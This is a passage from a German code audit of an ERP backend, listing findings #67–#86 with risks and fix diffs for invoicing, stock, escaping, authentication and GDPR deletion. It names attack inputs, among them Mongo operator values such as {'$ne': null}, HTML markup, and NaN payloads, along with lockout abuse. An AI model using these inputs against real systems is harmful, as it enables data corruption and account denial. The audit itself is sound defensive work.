Grund, warum es `number_counters` überhaupt gibt.

**Fix:** Auf den persistenten Zähler umstellen; `_max_suffix` belegt ihn beim
ersten Lauf korrekt vor.

```diff
 async def generate_delivery_note_number(db) -> str:
-    from routes.helpers import _get_number_config, _format_number
-    year = datetime.now().year
-    ...
-    return _format_number(prefix, cfg["include_year"], cfg["digits"], last_num + 1)
+    from routes.helpers.numbering import generate_delivery_note_number as _nummer
+    return await _nummer(db)
```

In `numbering.py` einen Generator nach dem Muster der übrigen Belegarten
ergänzen, mit `seed` über `_max_suffix("delivery_notes", "delivery_note_number")`.

**Aufwand:** S

---

### #67 | hoch | K — Auto-Rechnung bepreist nach Produkt statt nach Position | `backend/routes/warehouse.py:1373-1378, 1404-1420`

**Problem:** Die automatische Ausgangsrechnung baut ihre Zuordnung über
`article_id`:

```python
oc_items_map[aid] = it          # Schluessel: article_id
...
oc_item = oc_items_map.get(article_id, {})
price_per_1000 = float(oc_item.get("sales_price_per_1000") or oc_item.get("price_per_1000") or 0)
```

Im Vokabular dieses Systems ist `article` das **Produkt**, der Artikel ist die
Variante (CLAUDE.md §11). Zwei Positionen desselben Produkts in verschiedenen
Größen oder Ausführungen fallen damit auf denselben Schlüssel, und das
Dictionary behält die zuletzt eingetragene.

**Risiko:** Die Rechnung bepreist die zweite Position mit dem Preis der ersten.
Das fällt niemandem auf, weil die Rechnung automatisch entsteht und die Zahl
plausibel aussieht. Nebenbefund in derselben Zeile:
`pi.get("quantity_packed", pi.get("quantity", 0))` — ein Packing-Item führt kein
Feld `quantity`, der Ersatzwert ist immer 0.

**Fix:** Über die Positionsnummer zuordnen, die am Packing-Item steht.

```diff
-            aid = it.get("article_id")
-            if aid:
-                oc_items_map[aid] = it
+            schluessel = it.get("position_number") or it.get("variant_id") or it.get("article_id")
+            if schluessel is not None:
+                oc_items_map[schluessel] = it
...
-            oc_item = oc_items_map.get(article_id, {})
+            oc_item = (oc_items_map.get(pi.get("position_number"))
+                       or oc_items_map.get(pi.get("variant_id"))
+                       or oc_items_map.get(article_id) or {})
-            quantity = pi.get("quantity_packed", pi.get("quantity", 0))
+            quantity = pi.get("quantity_packed") or pi.get("quantity_production") or 0
```

**Aufwand:** S

---

### #68 | hoch | K — Zahlung auf stornierte Rechnung, Zahlungsliste als Read-Modify-Write | `backend/routes/invoices.py:1504-1620`

**Problem:** Drei Dinge in einem Endpunkt.

1. `confirm_payment` prüft den Status nicht. Eine Zahlung lässt sich auf einer
   `storniert`en Rechnung erfassen, und mit `is_full_payment` (Default **`True`**)
   wechselt sie danach auf `paid` — aus einem Endzustand heraus, den
   `assert_status_wechsel` am Status-Endpunkt gerade verbietet.
2. Die Zahlungsliste wird gelesen, in Python ergänzt und absolut zurückgeschrieben.
   Zwei gleichzeitige Teilzahlungen: eine verschwindet, `paid_amount` stimmt nicht.
3. Der Gutschriftbetrag wird **vor** dem bedingten `update_one` auf die Gutschrift
   angerechnet. Ist sie inzwischen anderweitig verrechnet, zählt der Betrag doppelt.

**Risiko:** Stille Falschstände in der Liste offener Posten, im Mahnwesen und im
DATEV-Export — genau die Zahlen, die der Steuerberater übernimmt.

**Fix:**

```diff
+    if invoice.get("status") == "storniert":
+        raise HTTPException(status_code=409, detail="Stornierte Rechnung nimmt keine Zahlung mehr an")
+    is_full_payment = bool(data.get("is_full_payment", False))
...
-    payments = invoice.get("payments", [])
-    payments.append(payment_entry)
-    await db.invoices.update_one({"id": invoice_id}, {"$set": {"payments": payments, "paid_amount": total_paid, ...}})
+    await db.invoices.update_one(
+        {"id": invoice_id, "status": {"$ne": "storniert"}},
+        {"$push": {"payments": payment_entry},
+         "$inc": {"paid_amount": amount + credit_total + skonto_amount},
+         "$set": {...}})
```

Gutschriften erst bedingt verrechnen, dann den Betrag anrechnen.

**Aufwand:** M

---

### #69 | hoch | K — Bestandskorrektur schreibt absolut ohne Bedingung | `backend/services/logistics_service.py:1237-1255`

**Problem:** `correct_stock_quantity` liest die Menge, rechnet die Differenz in
Python und schreibt absolut:

```python
before = int(item.get("quantity_production") or 0)
await db.packing_items.update_one({"id": item["id"]},
    {"$set": {"quantity_production": quantity, ...},
     "$push": {"stock_movements": stock_movement("correction", quantity - before, ...)}})
```

Damit ist die Korrektur die einzige Lagerbuchung, die Fix #6 nicht folgt.
Zusätzlich lassen sich reservierte Positionen (`planned_customer_id`) über
diesen Weg „korrigieren".

**Risiko:** Los mit 10.000 Stück, Inventurdialog offen, Eingabe 9.500. Parallel
entnimmt jemand 8.000 per FIFO (`$inc` auf 2.000, Bewegung −8.000). Die Korrektur
schreibt 9.500. Der Bestand behauptet 9.500, im Regal liegen 1.500, und die
zurückgerechnete Zugangsbewegung zeigt 18.000. Eine Inventur, die den Bestand
verfälscht, statt ihn zu berichtigen.

**Fix:**

```diff
-    await db.packing_items.update_one({"id": item["id"]}, {...})
+    res = await db.packing_items.update_one(
+        {"id": item["id"], "quantity_production": before,
+         "planned_customer_id": {"$in": [None, ""]}},
+        {...})
+    if res.matched_count == 0:
+        raise HTTPException(status_code=409,
+                            detail="Position wurde zwischenzeitlich veraendert - bitte neu laden")
```

**Aufwand:** S

---
### #70 | mittel | S — Der gesamte Frontend-Quelltext liegt öffentlich | `frontend/Dockerfile:22-27`, `frontend/nginx.conf:33-35`

**Problem:** `GENERATE_SOURCEMAP` wird nirgends gesetzt (Repo-weit null Treffer),
und der Default von Create React App erzeugt Source Maps. Der Build im
Hauptcheckout enthält `main.*.js.map` mit 3,7 MB und `vendors.*.js.map` mit
3,0 MB, beide per `sourceMappingURL` referenziert. Das Image kopiert `build/`
vollständig, nginx liefert alles aus.

**Risiko:** Auf dem öffentlichen Demo-Server kann **ohne Anmeldung** der
komplette Quelltext des Frontends heruntergeladen werden, samt Kommentaren. Die
Kommentare dieses Projekts sind ungewöhnlich ausführlich und beschreiben unter
anderem frühere Schwachstellen, die Rechtelogik und jeden API-Pfad. Das ist kein
Exploit, aber es nimmt einem Angreifer die gesamte Aufklärungsarbeit ab.

**Fix:**

```diff
 ARG REACT_APP_BACKEND_URL=
 ENV REACT_APP_BACKEND_URL=$REACT_APP_BACKEND_URL
+# Keine Source Maps ins Image: sie legen den kompletten Quelltext offen.
+ENV GENERATE_SOURCEMAP=false
 RUN yarn build
```

Zweite Sperre in `frontend/nginx.conf`: `location ~* \.map$ { return 404; }`.
Danach auf dem Server einmal `--build` fahren und
`curl -I https://<domain>/static/js/main.*.js.map` gegenprüfen.

**Aufwand:** S

---

### #71 | mittel | S — Der Entwicklungs-Stack verschickt echte E-Mails | `docker-compose.yml:68-82`, `backend/server.py:19`

**Problem:** `docker-compose.server.yml:67` setzt `RESEND_API_KEY` bewusst leer,
damit auf dem Demo-Server nichts hinausgeht. `docker-compose.yml` setzt die
Variable **gar nicht**, mountet aber `./backend` komplett in den Container, und
`server.py` lädt `backend/.env` mit `override=False`. Jeder Wert, den Compose
nicht setzt, kommt damit aus der lokalen Datei.

Im Hauptcheckout existiert `backend/.env` und enthält einen Resend-Schlüssel,
dessen Präfix `re_cMCZm` mit dem Schlüssel übereinstimmt, den Befund #2 als
kompromittiert führt und der laut Protokoll rotiert wurde. Entweder wurde er
nicht rotiert, oder die lokale Datei trägt den toten alten Wert.

**Risiko:** Ein Klick auf „Angebot senden" im lokalen Docker geht an die echte
Adresse im Datensatz. Genau das, was `server.env.example` für den Server
ausdrücklich verhindert. Falls der Schlüssel noch gültig ist, ist zusätzlich ein
als kompromittiert dokumentiertes Zugangsdatum weiter in Benutzung.

**Fix:**

```diff
       - JWT_SECRET=${JWT_SECRET:?JWT_SECRET fehlt - mit `openssl rand -hex 32` erzeugen}
+      # Der Dev-Stack versendet nie echt: leer gesetzt schlaegt die lokale
+      # backend/.env nicht mehr durch (load_dotenv laeuft mit override=False).
+      - RESEND_API_KEY=${RESEND_API_KEY:-}
+      - SENDER_EMAIL=${SENDER_EMAIL:-}
```

Unabhängig davon im Resend-Dashboard prüfen, ob der Schlüssel mit diesem Präfix
noch existiert, und ihn gegebenenfalls widerrufen.

**Aufwand:** S

---

### #72 | mittel | S — Gespeicherte Stammdaten stehen unescaped im Mail-HTML | `backend/services/email_service.py` (rund 40 Stellen), `frontend/src/components/purchase/inquiry/PurchaseInquiryEmailModal.js:535`

**Problem:** Fix #7 hat den **Freitext des Versanddialogs** escaped. Die Werte,
die aus der Datenbank kommen, laufen weiterhin roh in die f-Strings der
Mail-Vorlagen: `article_name` und `variant_number` (`:369`, `:503`, `:879`,
`:1039`, `:1265`), `delivery_terms` und `payment_terms` (`:378`, `:511`),
`quote.notes` und `order.notes` (`:411`, `:544`), Positionsnotizen (`:933`),
Optionslabels und Schmückungen (`:54`, `:641`) sowie `self.company_name` an
sechs Stellen. Nur die Template-Werte sind abgesichert
(`template_renderer._escape`).

Dieselben Bausteine gehen als Vorschau ins Frontend und werden dort **inline im
App-DOM** gerendert (`dangerouslySetInnerHTML` mit DOMPurify in der
Standardkonfiguration). DOMPurify entfernt Skripte und Ereignis-Attribute, lässt
aber `style`, `<style>`, `<form>` und Links stehen.

**Risiko:** Ein Mitarbeiter mit Stammdatenrecht hinterlegt in einem Produktnamen
Markup. Beim nächsten Versand durch einen beliebigen Kollegen geht es mit
Firmenabsender hinaus; in der Vorschau kann ein positioniertes `<div>` das Modal
überlagern und eine Anmeldemaske vortäuschen. Das ist derselbe Vektor, den #7
für den Freitext geschlossen hat, nur über die gespeicherten Daten.

**Fix:** An den Rändern escapen statt an 40 Einzelstellen. `set_company_name`,
`_tr_setting`, `_decorate` und die Positionsaufbereitung je einmal durch
`html.escape` führen, `notes`-Felder durch `clean_text_block`. Im Frontend die
Vorschau strenger säubern:

```diff
-DOMPurify.sanitize(emailPreview)
+DOMPurify.sanitize(emailPreview, {
+  FORBID_TAGS: ['style', 'form', 'input', 'button', 'svg', 'math'],
+  FORBID_ATTR: ['style'],
+})
```

Regressionstest: Angebot mit `notes="<img src=x>"` → das erzeugte HTML enthält
`&lt;img`.

**Aufwand:** M

---

### #73 | mittel | K — Die Abweichungs-Mail kommt seit Fix #7 als Tag-Salat beim Kunden an | `frontend/src/components/warehouse/deviation/DeviationEmailModal.js:70-88`, `backend/routes/warehouse.py:809`

**Problem:** Die Oberfläche baut den Mailrumpf als HTML zusammen und schickt ihn
als `body`:

```js
return `<p>${introHtml}</p>${table}<p>${closing}</p>...`;
```

Das Backend escaped ihn seit Fix #7 vollständig:

```python
body = clean_text_block(data.get("body"))
```

`clean_text_block` ist `html.escape` plus Umbruchersetzung. Sicherheitsseitig ist
das richtig — nur passt es nicht zu dem, was der Client schickt.

**Risiko:** Jede Toleranzabweichung aus dem Wareneingang erreicht den Kunden als
sichtbarer Quelltext (`&lt;p&gt;Sehr geehrte…&lt;table style=…`). Das
Kennzeichen `deviation_email_sent` wird trotzdem gesetzt, der Vorgang gilt intern
als erledigt. Die Vorschau im Dialog zeigt gerendertes HTML und verschleiert den
Fehler. Die Tests schicken nur `"body": "Testtext"` und treffen den Fall nicht.

**Fix:** Der Server rendert die Mail selbst — die Bausteine dafür hat er in
`preview_deviation_email` bereits. Der Client schickt nur noch Textteile:

```diff
-        body: buildHtml(),
+        intro_text: intro, closing_text: closing, sign_off: signOff,
```

```diff
-    body = clean_text_block(data.get("body"))
+    teile = await _deviation_parts(db, order, idx, data.get("language", "de"))
+    rows = "".join(f"<tr><td><strong>{esc(r['label'])}</strong></td>"
+                   f"<td>{esc(r['value'])}</td></tr>" for r in teile["table_rows"])
+    body = (f"<p>{clean_text_block(data.get('intro_text') or teile['intro_text'])}</p>"
+            f"<table>{rows}</table>"
+            f"<p>{clean_text_block(data.get('closing_text') or teile['closing_text'])}</p>")
```

Test: der erzeugte Rumpf enthält `<table>` und **kein** `&lt;`.

**Aufwand:** M

---

### #74 | mittel | S — Transportbezeichner unescaped im Angebots-PDF | `backend/services/pdf_service.py:1148, 1158, 1168, 1172, 1191`

**Problem:** `combinations[].label` und `combo_selections[].baseName` gehen ohne
`esc()` in das PDF-HTML. Die Werte stammen aus `quote.transport_calculation_data`,
und dieses Feld ist ein Modellfeld vom Typ `Optional[dict]`, das **nicht** in
`QUOTE_GESPERRT` steht — über `PUT /sales-quotes/{id}` also frei beschreibbar,
Inhalt völlig ungeprüft. Die Auftragsbestätigung erbt das Feld.

**Risiko:** Ein Mitarbeiter mit `can_edit_sales` setzt Markup in den Beleg, der
an den Kunden geht. Der Ressourcen-Filter aus #5 verhindert Datei- und
Netzzugriff, nicht aber die Inhaltsfälschung: ein `<style>`-Block blendet
Summenzeilen aus, und in der Oberfläche sieht der Beleg unverändert aus.

**Fix:**

```diff
-            label = combo.get("label", "")
+            label = esc(combo.get("label", ""))
...
-                base_name = sel.get("baseName", "")
+                base_name = esc(sel.get("baseName", ""))
```

Alternativ am Funktionsanfang `tcd = esc_deep(quote.get("transport_calculation_data"))`.
Dazu die Prüfregel in `tests/test_pdf_escaping.py` um diese beiden Platzhalter
erweitern.

**Aufwand:** S

---

### #75 | mittel | S — Mongo-Operatoren an zehn Stellen, die der Sucher aus #26 nicht sieht | siehe Tabelle

**Problem:** `as_id()` sitzt an den sechs Stellen aus #26. Der zugehörige Test
erkennt aber nur Zeilen der Form `find_one({"id": data.get(…`. Sobald der Wert
vorher in eine Variable wandert, ist er blind — und dort geht er unverändert in
die Query:

| Endpunkt | Fundstelle | Wirkung mit `{"$ne": null}` |
|---|---|---|
| `POST /packing-items/ungroup-freight` | `logistics.py:390-395` | **alle** Frachtgruppen aufgelöst |
| `POST /packing-items/toggle-urgent-group` | `logistics.py:420-427` | alle Positionen dringend |
| `POST /packing-items/toggle-anonymous-group` | `logistics.py:451-457` | alle Positionen anonym |
| `POST /warehouse/packing/ungroup-pallet` | `warehouse.py:1164-1169` | alle Paletten aufgelöst |
| `PUT /warehouse/packing/update` | `warehouse.py:1068-1088` | fremde Position bekommt die Packmenge |
| `PUT /warehouse/outgoing/update-status` | `warehouse.py:1248-1260` | fremde Fracht wechselt Status, bei `picked_up` samt Rechnung |
| `PUT /credit-notes/{id}/settle` | `invoices.py:490-493` | Gutschrift gegen eine beliebige Rechnung verrechnet |
| `POST /purchase-orders/quick-create` | `purchase.py:896-913` | Bestellung auf den erstbesten Kunden oder Lieferanten |
| `PATCH /sales-inquiries/{id}/folder` | `sales.py:413-426` | das Objekt wird als `folder_id` gespeichert (siehe #76) |
| `POST /*/combine` | `purchase.py:1080`, `sales.py:792` | trifft zweimal denselben Beleg; die Reservierung fängt es mit 409 ab |

**Risiko:** Wie in #26 beschrieben — „irgendein Beleg" statt „dieser Beleg", nun
aber an Stellen mit Massenwirkung (`update_many` über alle Gruppen) und mit
Buchungsfolge.

**Fix:** `as_id`/`optional_id` an allen zehn Stellen, `bool()` um die
Umschalt-Werte, und den Sucher um Variablenzuweisungen erweitern:

```diff
-    group_id = data.get("freight_group_id")
+    group_id = as_id(data.get("freight_group_id"), "freight_group_id")
-    is_urgent = data.get("is_urgent", True)
+    is_urgent = bool(data.get("is_urgent", True))
```

```diff
+    # Zweiter Durchlauf: Namen, die per `x = data.get(...)` belegt wurden, sind
+    # ebenfalls Rumpfwerte; ein `{"feld": x}` in einer Query ohne as_id ist ein Fund.
+    zuweisung = re.compile(r'^\s*([a-z_]+)\s*=\s*(?:%s)(?:\[|\.get\()' % "|".join(dict_args))
```

**Aufwand:** S für die Stellen, M für den Sucher

---

### #76 | mittel | K — Feldliste ohne Typprüfung: ein Beleg legt die ganze Übersicht lahm | `backend/routes/purchase.py:494`, `backend/routes/sales.py:413, 1015, 1350`, `backend/routes/invoices.py:344`

**Problem:** Die `dict`-Endpunkte prüfen Schlüssel, aber keine Werte. Was
geschrieben wird, muss später durch ein `response_model` — und dort fällt der
Beleg mit 500. `PUT /purchase-inquiries/{id}` filtert sogar nur vier Schlüssel
und lässt alles andere durch, einschließlich Punkt-Schlüsseln wie
`"items.0.quantity"`.

**Risiko:** Entscheidend ist, wo der Fehler landet. Die Listen bauen ihre Modelle
je Dokument ohne Auffangnetz (`sales.py:361`, `purchase.py:471`). Ein einziger
Beleg mit `folder_id: {"$ne": null}` oder einer Menge als Text legt damit die
**gesamte** Anfragen-Übersicht lahm, nicht nur diesen Beleg. Angebot und Rechnung
fallen immerhin nur auf ihrer Detailseite aus.

**Fix:** Vor dem Schreiben einmal gegen das Zielmodell validieren — 422 sofort
statt 500 später — und IDs durch `optional_id` führen.

```diff
+def validiere_gegen(model, existing: dict, daten: dict) -> None:
+    """422 statt 500 auf der Detailseite: das Ergebnis muss dem Modell genuegen."""
+    try:
+        model(**{**existing, **daten})
+    except ValidationError as e:
+        raise HTTPException(status_code=422, detail=[{"loc": x["loc"], "msg": x["msg"]}
+                                                     for x in e.errors()[:5]])
```

```diff
-    update_data = {k: v for k, v in inquiry_data.items() if k not in ['id', 'inquiry_number', 'created_at', 'created_by']}
+    update_data = filter_update(inquiry_data, PurchaseInquiry,
+                                GEMEINSAM_GESPERRT | {"inquiry_number", "project_number"})
+    validiere_gegen(PurchaseInquiry, existing, update_data)
```

Zusätzlich die beiden Listen wie `customers.py:210-219` je Dokument absichern.

**Aufwand:** M

---

### #77 | mittel | K — `NaN`, `Infinity` und negative Beträge kommen durch | `backend/models/` (kein einziges `ge=`), `backend/routes/invoices.py:1520`, `backend/routes/warehouse.py:864, 925`

**Problem:** In `backend/models/` steht **kein einziges** `ge=`, `gt=` oder
`max_length`. Python akzeptiert die JSON-Literale `NaN` und `Infinity`, und
Pydantic lässt sie bei `float` standardmäßig durch. Nachgestellt:
`InvoiceItemCreate(**json.loads('{"quantity": NaN, "price_per_1000": Infinity, "tax_rate": -19}'))`
ergibt genau diese Werte; `QuoteItem(quantity=-5, unit_price=-1.0)` wird
akzeptiert.

Dazu einzelne Endpunkte ohne Prüfung: `confirm_payment` nimmt `amount` roh
entgegen, `create_reorder` die Nachbestellmenge, `shift_item_week` Woche und
Jahr in beliebigem Typ.

**Risiko:** `document_totals` rechnet mit `nan` weiter; der Wert landet im PDF,
in der ZUGFeRD-XML und im DATEV-Stapel. Eine Rechnung mit `nan` lässt sich auch
per Storno nicht sauber neutralisieren. Ein Text in der Lieferwoche reißt den
Produktionsplan als Ganzes in einen Fehler.

**Fix:** Eine Basisklasse und Feldgrenzen, wo es um Geld und Mengen geht.

```diff
+class StrictNumbers(BaseModel):
+    model_config = ConfigDict(allow_inf_nan=False)
```

```diff
-class InvoiceItemCreate(BaseModel):
-    quantity: float = 0
-    price_per_1000: float = 0
-    tax_rate: float = 19.0
+class InvoiceItemCreate(StrictNumbers):
+    quantity: float = Field(0, ge=0)
+    price_per_1000: float = Field(0, ge=0)
+    tax_rate: float = Field(19.0, ge=0, le=100)
```

Für die `dict`-Endpunkte die vorhandenen Helfer `_menge`/`_positionsindex` aus
`warehouse.py:45-57` wiederverwenden.

**Aufwand:** M

---

### #78 | mittel | K — Statusfelder als freier Text: Lagerbestand per PUT verschiebbar | `backend/models/logistics.py:186`, `backend/models/purchase.py:231`

**Problem:** `PackingItemUpdate.status`, `PurchaseOrderUpdate.status`,
`RegisteredFreightUpdate.status` und `DeliveryNoteUpdate.status` sind
`Optional[str]`. Die Auftragsbestätigung hat im Gegensatz zum Angebot gar keine
Übergangsprüfung.

**Risiko:** `PUT /packing-items/{id} {"status": "versendet"}` auf eine
Lagerposition: die Menge ist aus dem Bestand verschwunden, denn `STOCK_STATUSES`
zählt `versendet` nicht, und es entsteht **keine** Bewegung — die Zugangsrückrechnung
stimmt danach nicht mehr. Umgekehrt holt `"offen"` eine längst versendete Menge
als Bestand zurück. An der Bestellung hebt `"cancelled"` die Doppelbestell-Sperre
auf, `"merged"` ohne `merged_into` lässt sie aus allen Filtern fallen.

**Fix:** `Literal` an den Update-Modellen, und am Packing-Item den Statuswechsel
für Lagerware sperren.

```diff
-    status: Optional[str] = None
+    status: Optional[Literal["offen", "in_verpackung", "fertig", "versendet"]] = None
```

```diff
+    if data.status is not None:
+        item = await db.packing_items.find_one({"id": item_id}, {"_id": 0, "customer_id": 1})
+        lager = await ensure_warehouse_customer(db)
+        if item and item.get("customer_id") == lager["id"]:
+            raise HTTPException(status_code=409,
+                                detail="Lagerware wechselt den Status nur ueber Auslagerung oder Korrektur")
```

**Aufwand:** S bis M

---

### #79 | mittel | S — Es gibt kein Anmeldeprotokoll | `backend/routes/auth.py:113-148`, `deploy/Caddyfile`, `backend/Dockerfile:83`

**Problem:** Der Zugriffs-Log von uvicorn ist mit gutem Grund aus (Fix #9), Caddy
hat keinen `log`-Block, und der Anmelde-Endpunkt schreibt **keine einzige**
Logzeile — weder bei Erfolg noch bei Fehlversuch noch beim Greifen der Sperre.
Die Zähler der Ratenbegrenzung leben nur im Prozess und sind nach einem Neustart
weg.

**Risiko:** Nach einem Vorfall lässt sich nicht beantworten, wer sich wann von wo
angemeldet hat und ob jemand Passwörter durchprobiert hat. Das fachliche
Protokoll (`sent_emails`, `audit_log`) deckt Belegvorgänge ab, nicht die
Anmeldung. Für die Bewertung einer Meldepflicht nach Art. 33 DSGVO fehlt damit
die Grundlage.

**Fix:** Datensparsam protokollieren — Nutzer-ID statt Adresse, Herkunfts-IP nur
beim Fehlversuch.

```diff
+logger = logging.getLogger(__name__)
...
     if not user or not password_ok or user.get("is_active") is False:
         login_ip_limiter.record_failure(ip)
         login_account_limiter.record_failure(account)
+        logger.warning("Anmeldung fehlgeschlagen ip=%s konto=%s",
+                       ip, user["id"] if user else "unbekannt")
         raise HTTPException(status_code=401, detail="Invalid credentials")
+    logger.info("Anmeldung erfolgreich user=%s", user["id"])
```

Dazu ein Caddy-Zugriffslog, das `Authorization` und den Query-String verwirft.
Die Aufbewahrungsfrist gehört zu den offenen Betreiberentscheidungen in
Abschnitt C.

**Aufwand:** S

---

### #80 | mittel | S — Ein Token überlebt den Passwortwechsel | `backend/routes/helpers/auth.py:36-40, 94-127`, `backend/routes/auth.py:211-215`

**Problem:** Das Anmelde-Token trägt nur `sub` und `exp`, kein `iat` und keine
Kennung. `change-password` und `set-password` schreiben zwar
`password_changed_at`, aber `get_current_user` liest das Feld nie. Es gibt keinen
Refresh, keine Rotation und keinen serverseitigen Abmeldeweg.

**Risiko:** Ein abgegriffenes Token bleibt nach dem Passwortwechsel bis zu
24 Stunden gültig — auch nach einem Admin-Reset, also genau in dem Moment, in dem
jemand einen Missbrauch beenden will. Der einzige Notausgang ist „Mitarbeiter
deaktivieren", und der sperrt den Betroffenen gleich mit aus.

**Fix:**

```diff
 def create_access_token(data: dict) -> str:
     to_encode = data.copy()
-    expire = datetime.now(timezone.utc) + timedelta(hours=JWT_EXPIRATION_HOURS)
-    to_encode.update({"exp": expire})
+    jetzt = datetime.now(timezone.utc)
+    to_encode.update({"iat": jetzt, "exp": jetzt + timedelta(hours=JWT_EXPIRATION_HOURS)})
```

```diff
     if user.get("is_active") is False:
         raise HTTPException(status_code=401, detail="Account deactivated")
+    geaendert = user.get("password_changed_at")
+    iat = payload.get("iat")
+    if geaendert and iat is not None and iat < geaendert.timestamp():
+        raise HTTPException(status_code=401, detail="Token durch Passwortwechsel ungueltig")
```

**Aufwand:** S

---

### #81 | mittel | S — Der zweite Passwortkanal ist ungebremst | `backend/routes/auth.py:193-216`

**Problem:** `change-password` prüft das aktuelle Passwort, aber ohne jede
Ratenbegrenzung — der Konto-Limiter wird dort weder abgefragt noch gefüttert.

**Risiko:** Wer ein Sitzungstoken hat, rät das aktuelle Passwort ohne Bremse
durch und setzt sich danach ein eigenes. Aus einem 24-Stunden-Zugriff wird ein
dauerhafter, und der Anmeldeschutz aus #23 ist umgangen. Die einzige Grenze sind
die Rechenkosten von bcrypt.

**Fix:** Denselben Limiter mit der Nutzer-ID als Schlüssel verwenden.

```diff
+    key = f"pw:{current_user.id}"
+    wait = login_account_limiter.retry_after(key)
+    if wait is not None:
+        raise _too_many_attempts(wait)
     user = await db.users.find_one({"id": current_user.id})
     if not user or not verify_password(data.current_password, user["password_hash"]):
+        login_account_limiter.record_failure(key)
         raise HTTPException(status_code=400, detail="Aktuelles Passwort ist falsch")
+    login_account_limiter.reset(key)
```

**Aufwand:** S

---

### #82 | mittel | S — Die Kontosperre lässt sich als Aussperr-Werkzeug benutzen | `backend/routes/auth.py:123-128, 141-147`

**Problem:** Der Konto-Limiter ist allein über die E-Mail-Adresse geschlüsselt.
Zehn falsche Passwörter von **irgendeiner** Adresse sperren das Konto für
15 Minuten, und geräumt wird der Zähler nur durch eine erfolgreiche Anmeldung —
genau die lässt die Sperre nicht mehr zu. Auch `set-password` durch einen Admin
setzt ihn nicht zurück.

**Risiko:** Wer die Adresse des Administrators kennt, und die steht in jeder
Mail und im Impressum, hält ihn mit einem kurzen Skript dauerhaft draußen. Auf
dem öffentlich erreichbaren Demo-Server geht das ohne jedes Zugangsdatum. Der
Betroffene sieht nur „Zu viele Anmeldeversuche", und der Admin-Reset hilft nicht.

**Fix:** Die harte Sperre auf das Paar aus Konto und Herkunft legen, das reine
Kontolimit deutlich höher setzen, damit es nur noch verteiltes Raten fängt, und
beim Zurücksetzen des Passworts räumen.

```diff
-    for limiter, key in ((login_ip_limiter, ip), (login_account_limiter, account)):
+    for limiter, key in ((login_ip_limiter, ip),
+                         (login_account_limiter, f"{account}|{ip}"),
+                         (login_account_global_limiter, account)):
```

**Aufwand:** S bis M

---

### #83 | mittel | D — Die Empfängeradresse überlebt die Löschung des Kunden | `backend/routes/helpers/loeschen.py:57`, `backend/routes/helpers/versand.py:225`

**Problem:** `belege_bereinigen` entfernt `contact_person`, `contact_person_id`,
`contacts` und `internal_notes`. Das Versandprotokoll ist zwar Fundstelle in der
Auskunftstabelle, führt aber keines dieser Felder — die Klartextadresse des
Ansprechpartners in `sent_emails.recipient` bleibt also stehen, obwohl sie am
Stammsatz gerade gelöscht wurde. Dasselbe gilt für `order_confirmation_email` und
`invoice_email` am Laufzettel.

**Risiko:** Ein Löschbegehren wird für die Kontaktdaten nur zur Hälfte erfüllt,
und die Adresse bleibt über die Versandhistorie des Belegs sichtbar. Die eigene
Regel aus §5.12a sagt ausdrücklich, dass Auskunft und Löschung nicht
auseinanderlaufen dürfen.

**Fix:** Sammlungsspezifische Felder ergänzen und die Adresse auf ihre Domain
reduzieren, damit die Frage „ging ein Beleg an eine fremde Domain?" beantwortbar
bleibt.

```diff
+BELEG_GEHT_JE_SAMMLUNG = {"sent_emails": ("recipient",),
+                          "running_sheets": ("order_confirmation_email", "invoice_email")}
...
-            {"$unset": {feld: "" for feld in BELEG_GEHT}},
+            {"$unset": {feld: "" for feld in
+                        BELEG_GEHT + BELEG_GEHT_JE_SAMMLUNG.get(fundstelle.sammlung, ())}},
```

**Aufwand:** S

---

### #84 | mittel | D — Frachtdokumente bleiben als verwaiste Dateien liegen | `backend/routes/logistics.py:792-798`

**Problem:** `DELETE /registered-freight/{id}` ist ein nacktes `delete_one`. Das
Löschen eines **einzelnen** Dokuments direkt darunter (`:897`) macht es richtig
und entfernt die Datei mit `os.remove` — beim Löschen der ganzen Fracht
verschwindet nur der Datensatz samt Dateiliste.

**Risiko:** Frachtpapiere mit Namen und Unterschriften bleiben ohne jeden
Verweis im Upload-Volume liegen. Sie sind über die Anwendung nicht mehr
auffindbar, damit auch nicht mehr löschbar und nicht von der Auskunft erfasst,
wandern aber in jede Sicherung.

**Fix:**

```diff
-    result = await db.registered_freight.delete_one({"id": freight_id})
-    if result.deleted_count == 0:
+    freight = await db.registered_freight.find_one({"id": freight_id}, {"_id": 0, "documents": 1})
+    if not freight:
         raise HTTPException(status_code=404, detail="Freight not found")
+    for d in freight.get("documents") or []:
+        pfad = d.get("file_path") or ""
+        if pfad.startswith(UPLOAD_DIR) and os.path.exists(pfad):
+            os.remove(pfad)
+    await db.registered_freight.delete_one({"id": freight_id})
```

Für den Altbestand ein idempotentes Aufräumskript in `backend/scripts/`.

**Aufwand:** S

---

### #85 | mittel | D — Handelsvertreter werden als einzige hart gelöscht | `backend/routes/invoices.py:963-975`

**Problem:** `DELETE /commission-partners/{id}` ist die letzte Löschung im
System, die noch `delete_one` ohne `loeschen.loesche_geschaeftspartner` ist —
obwohl die Auskunftstabelle `PARTNER` existiert und für Kunden, Lieferanten und
Mitarbeiter längst der Weg über das Löschkonzept führt. Es gibt weder eine
Referenzprüfung noch `geloescht_am` im Modell noch eine Sperre beim
Bearbeiten.

**Risiko:** `commissions.partner_id` zeigt danach ins Leere; die
Provisionsabrechnung als Buchungsbeleg verliert ihren Empfänger. Wer das weiß,
löscht den Satz nie — dann gibt es für diese Personengruppe **gar keine**
Löschung.

**Fix:** Denselben Weg gehen wie bei Lieferanten; Name und Anschrift bleiben als
Abrechnungsempfänger stehen, die Kontaktdaten fallen weg.

```diff
-    result = await db.commission_partners.delete_one({"id": partner_id})
-    if result.deleted_count == 0:
-        raise HTTPException(status_code=404, detail="Commission partner not found")
-    return {"message": "Commission partner deleted successfully"}
+    return await loeschen.loesche_geschaeftspartner(
+        db, sammlung="commission_partners", satz=partner,
+        fundstellen=auskunft.PARTNER, werte=[partner_id],
+        pseudonym=loeschen.partner_pseudonym)
```

plus `geloescht_am` im Modell und `assert_nicht_pseudonymisiert` im PUT.

**Aufwand:** S bis M

---
### #86 | mittel | K — Musterbestätigung: zweimal buchbar, absolutes Schreiben | `backend/routes/samples.py:270-310`, `backend/services/sample_service.py:82-95`

**Problem:** `confirm_packing_sample_request` bucht erst ins Musterlager und
setzt **danach** `quantity_production = available - quantity` absolut sowie
`sample_request` auf `None`. `book_sample_in` selbst schreibt die neue Menge
ebenfalls absolut (`$set` statt `$inc`), und es gibt keinen Unique-Index auf
`(article_id, property_hash)`.

**Risiko:** Zwei gleichzeitige Bestätigungen — zwei Lagermitarbeiter oder ein
